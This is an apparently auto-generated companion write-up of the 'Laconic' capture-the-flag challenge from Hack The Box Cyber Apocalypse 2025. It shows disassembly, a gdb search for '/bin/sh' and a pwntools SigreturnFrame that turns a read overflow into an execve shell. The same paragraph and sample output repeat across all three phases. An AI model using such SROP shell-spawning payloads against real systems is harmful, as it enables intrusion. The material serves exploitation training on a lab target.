# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E467CE1C4E82A88C`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: pwn/[Easy] Laconic/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Easy]%20Laconic/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Laconic ​ 26th Dec 2024 / Document No. DYY.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Concept

Laconic ​ 26th Dec 2024 / Document No. DYY.102.XX ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Very Easy ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Assembly.

## Tools

python, gdb, checksec

## Phases

### analysis: Disassembly

Starting with _start(): That's the whole binary, we see there is a huge buffer overflow at SYS_read because rdx reads up to 0x106 bytes. Luckily, we have a pop rax gadget, making it easy to perform SROP. First of all, we need to find a possible /bin/sh address. Now that we have this, we can craft the SROP chain. After crafting the frame, we send the payload to trigger the vulnerability and get shell.

```c
► 0x43000        mov    rdi, 0                 RDI => 0
   0x43007      mov    rsi, rsp               RSI => 0x7fffffffde50 ◂— 1
   0x4300a     sub    rsi, 8                 RSI => 0x7fffffffde48 (0x7fffffffde50 - 0x8)
   0x4300e     mov    rdx, 0x106             RDX => 0x106
   0x43015     syscall  
   0x43017     ret    
 
   0x43018     pop    rax
   0x43019     ret
```

**Expected:** Running solver remotely at 0.0.0.0 1337

[*] Gadgets: 
		pop rax: 0x43018
		syscall: 0x43015
		/bin/sh: 0x43238

[*] Sedning SROP chain..

[+] Done!

Flag -> <REDACTED_FLAG>

### analysis: Disassembly (command 2)

Starting with _start(): That's the whole binary, we see there is a huge buffer overflow at SYS_read because rdx reads up to 0x106 bytes. Luckily, we have a pop rax gadget, making it easy to perform SROP. First of all, we need to find a possible /bin/sh address. Now that we have this, we can craft the SROP chain. After crafting the frame, we send the payload to trigger the vulnerability and get shell.

```bash
pwndbg> find 0x43000, 0x43900, "/bin/sh"
0x43238
1 pattern found.
pwndbg> x/s 0x43238
0x43238:  "/bin/sh"
```

**Expected:** Running solver remotely at 0.0.0.0 1337

[*] Gadgets: 
		pop rax: 0x43018
		syscall: 0x43015
		/bin/sh: 0x43238

[*] Sedning SROP chain..

[+] Done!

Flag -> <REDACTED_FLAG>

### analysis: Disassembly (command 3)

Starting with _start(): That's the whole binary, we see there is a huge buffer overflow at SYS_read because rdx reads up to 0x106 bytes. Luckily, we have a pop rax gadget, making it easy to perform SROP. First of all, we need to find a possible /bin/sh address. Now that we have this, we can craft the SROP chain. After crafting the frame, we send the payload to trigger the vulnerability and get shell.

```python
# Srop
frame     = SigreturnFrame()
frame.rax = 0x3b            # syscall number for execve
frame.rdi = binsh           # pointer to /bin/sh
frame.rsi = 0x0             # NULL
frame.rdx = 0x0             # NULL
frame.rip = rop.syscall[0]
```

**Expected:** Running solver remotely at 0.0.0.0 1337

[*] Gadgets: 
		pop rax: 0x43018
		syscall: 0x43015
		/bin/sh: 0x43238

[*] Sedning SROP chain..

[+] Done!

Flag -> <REDACTED_FLAG>

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `pwn/[Easy] Laconic/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Easy]%20Laconic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
